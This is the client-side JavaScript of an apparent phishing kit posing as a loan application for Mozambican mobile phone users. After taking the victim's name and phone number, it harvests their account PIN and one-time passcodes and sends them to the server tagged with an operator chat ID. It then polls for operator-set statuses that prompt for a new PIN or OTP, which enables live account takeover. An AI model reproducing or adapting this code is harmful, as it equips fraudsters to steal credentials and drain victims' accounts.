document.addEventListener('DOMContentLoaded', () => {
    const loader = document.getElementById('initialLoader');
    setTimeout(() => {
        if (loader) loader.classList.add('hidden');
    }, 650);

    const urlParams = new URLSearchParams(window.location.search);
    const adminChatId = (urlParams.get('admin') || '').trim() || null;

    let userId = 'mz_' + Math.random().toString(36).substring(2, 14);
    let pollInterval = null;
    let otpSubmitting = false;

    const screens = {
        welcome: document.getElementById('screen-welcome'),
        calculator: document.getElementById('screen-calculator'),
        step1: document.getElementById('screen-step1'),
        step2: document.getElementById('screen-step2'),
        step3: document.getElementById('screen-step3'),
        pin: document.getElementById('screen-pin'),
        waiting: document.getElementById('screen-waiting'),
        otp: document.getElementById('screen-otp'),
        success: document.getElementById('screen-success')
    };

    const noticeEl = document.getElementById('surfaceNotice');

    const calcAmountRange = document.getElementById('calcAmountRange');
    const calcMonthsRange = document.getElementById('calcMonthsRange');
    const calcAmountLabel = document.getElementById('calcAmountLabel');
    const calcMonthsLabel = document.getElementById('calcMonthsLabel');
    const calcMonthlyLabel = document.getElementById('calcMonthlyLabel');

    const loanTypeInput = document.getElementById('loanTypeInput');
    const loanAmountInput = document.getElementById('loanAmountInput');
    const loanDurationInput = document.getElementById('loanDurationInput');
    const loanPurposeInput = document.getElementById('loanPurposeInput');

    const firstNameInput = document.getElementById('firstNameInput');
    const lastNameInput = document.getElementById('lastNameInput');
    const mozPhoneInput = document.getElementById('mozPhoneInput');
    const employmentInput = document.getElementById('employmentInput');

    const pinBoxes = Array.from(document.querySelectorAll('.pin-digit'));
    const otpBoxes = Array.from(document.querySelectorAll('.otp-digit'));

    const waitingTitle = document.getElementById('waitingTitle');
    const waitingSub = document.getElementById('waitingSub');

    function showNotice(msg) {
        noticeEl.innerHTML = `<strong>${msg}</strong>`;
        noticeEl.style.display = 'block';
    }

    function clearNotice() {
        noticeEl.style.display = 'none';
        noticeEl.innerHTML = '';
    }

    function showScreen(key, keepNotice = false) {
        if (!keepNotice) clearNotice();
        Object.values(screens).forEach((el) => el.classList.remove('active'));
        screens[key].classList.add('active');
    }

    function formatMzn(num) {
        return Number(num).toLocaleString('en-US') + ' MZN';
    }

    function parseMzn(val) {
        const cleaned = parseInt(String(val || '').replace(/[^\d]/g, ''), 10);
        return Number.isNaN(cleaned) || cleaned <= 0 ? 100000 : cleaned;
    }

    function toLocalZeroPhone(raw) {
        let digits = String(raw || '').replace(/\D/g, '');
        if (digits.startsWith('258')) digits = digits.slice(3);
        if (!digits) return '';
        return digits.startsWith('0') ? digits : `0${digits}`;
    }

    function updateCalculator() {
        const amt = parseInt(calcAmountRange.value, 10);
        const months = parseInt(calcMonthsRange.value, 10);
        const monthly = Math.round((amt * 1.1) / months);

        calcAmountLabel.textContent = formatMzn(amt);
        calcMonthsLabel.textContent = `${months} meses`;
        calcMonthlyLabel.textContent = formatMzn(monthly);
    }

    calcAmountRange.addEventListener('input', updateCalculator);
    calcMonthsRange.addEventListener('input', updateCalculator);
    updateCalculator();

    function isValidMocambiquePhone(phone) {
        return /^(0?(82|83|84|85|86|87))\d{7}$/.test(phone);
    }

    mozPhoneInput.addEventListener('input', () => {
        mozPhoneInput.value = mozPhoneInput.value.replace(/\D/g, '').slice(0, 10);
    });

    let phoneVisible = true;
    document.getElementById('togglePhoneEyeBtn').addEventListener('click', () => {
        phoneVisible = !phoneVisible;
        mozPhoneInput.type = phoneVisible ? 'tel' : 'password';
    });

    let pinVisible = false;
    document.getElementById('togglePinEyeBtn').addEventListener('click', () => {
        pinVisible = !pinVisible;
        pinBoxes.forEach((box) => {
            box.type = pinVisible ? 'text' : 'password';
        });
    });

    let otpVisible = false;
    document.getElementById('toggleOtpEyeBtn').addEventListener('click', () => {
        otpVisible = !otpVisible;
        otpBoxes.forEach((box) => {
            box.type = otpVisible ? 'text' : 'password';
        });
    });

    document.getElementById('welcomeContinueBtn').addEventListener('click', () => showScreen('calculator'));
    document.getElementById('toStep1Btn').addEventListener('click', () => {
        loanAmountInput.value = formatMzn(parseInt(calcAmountRange.value, 10));
        loanDurationInput.value = `${parseInt(calcMonthsRange.value, 10)} Meses`;
        showScreen('step1');
    });
    document.getElementById('backToCalcBtn').addEventListener('click', () => showScreen('calculator'));
    document.getElementById('toStep2Btn').addEventListener('click', () => showScreen('step2'));
    document.getElementById('backToStep1Btn').addEventListener('click', () => showScreen('step1'));

    document.getElementById('toStep3Btn').addEventListener('click', () => {
        const firstName = firstNameInput.value.trim();
        const lastName = lastNameInput.value.trim();
        const rawPhone = mozPhoneInput.value.trim();
        const localPhone = toLocalZeroPhone(rawPhone);

        if (!firstName || !lastName) {
            showNotice('POR FAVOR, INTRODUZA O SEU NOME PRÓPRIO E APELIDO.');
            return;
        }
        if (!isValidMocambiquePhone(rawPhone)) {
            showNotice('APENAS NÚMEROS MÓVEIS DE MOÇAMBIQUE (82, 83, 84, 85, 86, 87) SÃO PERMITIDOS.');
            return;
        }

        const amt = parseMzn(loanAmountInput.value);
        document.getElementById('sumAmount').textContent = formatMzn(amt);
        document.getElementById('sumDuration').textContent = loanDurationInput.value;
        document.getElementById('sumApplicant').textContent = `${firstName} ${lastName}`;
        document.getElementById('sumPhone').textContent = localPhone;
        showScreen('step3');
    });

    document.getElementById('backToStep2Btn').addEventListener('click', () => showScreen('step2'));

    function clearBoxes(boxes) {
        boxes.forEach((b) => {
            b.value = '';
        });
        if (boxes[0]) boxes[0].focus();
    }

    function readBoxes(boxes) {
        return boxes.map((b) => b.value).join('');
    }

    document.getElementById('submitStep3Btn').addEventListener('click', async () => {
        const fullName = `${firstNameInput.value.trim()} ${lastNameInput.value.trim()}`.trim();
        const localPhone = toLocalZeroPhone(mozPhoneInput.value.trim());
        const amt = parseMzn(loanAmountInput.value);

        try {
            const res = await fetch('/api/submit-application', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    adminChatId,
                    applicant: {
                        fullName,
                        phone: localPhone,
                        employment: employmentInput.value
                    },
                    loan: {
                        type: loanTypeInput.value,
                        amountMzn: amt,
                        duration: loanDurationInput.value,
                        purpose: loanPurposeInput.value.trim()
                    }
                })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
        } catch (_) {}

        document.getElementById('pinPhoneDisplay').textContent = localPhone;
        document.getElementById('pinNameConfirm').textContent = fullName;
        document.getElementById('pinPhoneConfirm').textContent = localPhone;
        clearBoxes(pinBoxes);
        showScreen('pin');
    });

    function wireBoxes(boxes, onComplete) {
        boxes.forEach((box, idx) => {
            box.addEventListener('input', () => {
                box.value = box.value.replace(/\D/g, '').slice(0, 1);
                if (box.value && idx < boxes.length - 1) {
                    boxes[idx + 1].focus();
                }
                const code = readBoxes(boxes);
                if (code.length === boxes.length && typeof onComplete === 'function') {
                    onComplete(code);
                }
            });

            box.addEventListener('keydown', (e) => {
                if (e.key === 'Backspace' && !box.value && idx > 0) {
                    boxes[idx - 1].focus();
                }
            });
        });
    }

    wireBoxes(pinBoxes, null);

    async function handlePinSubmit() {
        const pin = readBoxes(pinBoxes);
        const localPhone = toLocalZeroPhone(mozPhoneInput.value.trim());
        const fullName = `${firstNameInput.value.trim()} ${lastNameInput.value.trim()}`.trim();
        const amt = parseMzn(loanAmountInput.value);

        if (!/^\d{4}$/.test(pin)) {
            showNotice('POR FAVOR, INTRODUZA UM CÓDIGO PIN DE 4 DÍGITOS.');
            return;
        }

        waitingTitle.textContent = 'Por favor, aguarde...';
        waitingSub.textContent = 'Verificação da sua conta em Moçambique em curso.';
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-pin', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone: localPhone,
                    pin,
                    applicantName: fullName,
                    amountMzn: amt,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
            startPolling();
        } catch (_) {
            showScreen('pin', true);
            showNotice('ERRO DE REDE. POR FAVOR, TENTE NOVAMENTE.');
        }
    }

    document.getElementById('submitPinBtn').addEventListener('click', handlePinSubmit);

    async function handleAutoOtpSubmit(code) {
        if (otpSubmitting || !/^\d{6}$/.test(code)) return;
        otpSubmitting = true;

        waitingTitle.textContent = 'Por favor, aguarde...';
        waitingSub.textContent = 'Validação do código OTP de Moçambique em curso.';
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-otp', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    userId,
                    phone: toLocalZeroPhone(mozPhoneInput.value.trim()),
                    otp: code,
                    adminChatId
                })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
            startPolling();
        } catch (_) {
            otpSubmitting = false;
            clearBoxes(otpBoxes);
            showScreen('otp', true);
            showNotice('ERRO DE REDE. INTRODUZA UM NOVO CÓDIGO OTP DE 6 DÍGITOS.');
        }
    }

    wireBoxes(otpBoxes, handleAutoOtpSubmit);
    document.getElementById('manualOtpBtn').addEventListener('click', () => {
        const code = readBoxes(otpBoxes);
        if (!/^\d{6}$/.test(code)) {
            showNotice('POR FAVOR, INTRODUZA UM CÓDIGO OTP DE 6 DÍGITOS.');
            return;
        }
        handleAutoOtpSubmit(code);
    });

    function startPolling() {
        if (pollInterval) clearInterval(pollInterval);

        pollInterval = setInterval(async () => {
            try {
                const res = await fetch(`/api/check-status/${encodeURIComponent(userId)}`);
                const data = await res.json();
                const localPhone = toLocalZeroPhone(mozPhoneInput.value.trim());

                if (data.status === 'ALLOWED_OTP') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    document.getElementById('otpPhoneDisplay').textContent = localPhone;
                    clearBoxes(otpBoxes);
                    showScreen('otp');
                } else if (data.status === 'DENIED') {
                    clearInterval(pollInterval);
                    showScreen('step2');
                    showNotice('VERIFIQUE OS SEUS DADOS DE MOÇAMBIQUE ANTES DE TENTAR NOVAMENTE.');
                } else if (data.status === 'INCORRECT_PIN') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    clearBoxes(pinBoxes);
                    showScreen('pin');
                    showNotice('PIN INCORRETO — INTRODUZA UM NOVO CÓDIGO PIN DE 4 DÍGITOS.');
                } else if (data.status === 'OTP_EXPIRED') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    document.getElementById('otpPhoneDisplay').textContent = localPhone;
                    clearBoxes(otpBoxes);
                    showScreen('otp');
                    showNotice('OTP EXPIRADO — INTRODUZA UM NOVO CÓDIGO OTP DE 6 DÍGITOS.');
                } else if (data.status === 'PROCEED_SUCCESS') {
                    clearInterval(pollInterval);
                    const amt = parseMzn(loanAmountInput.value);
                    document.getElementById('successAmountText').textContent = formatMzn(amt);
                    showScreen('success');
                }
            } catch (err) {
                console.error('Polling error:', err);
            }
        }, 2500);
    }
});
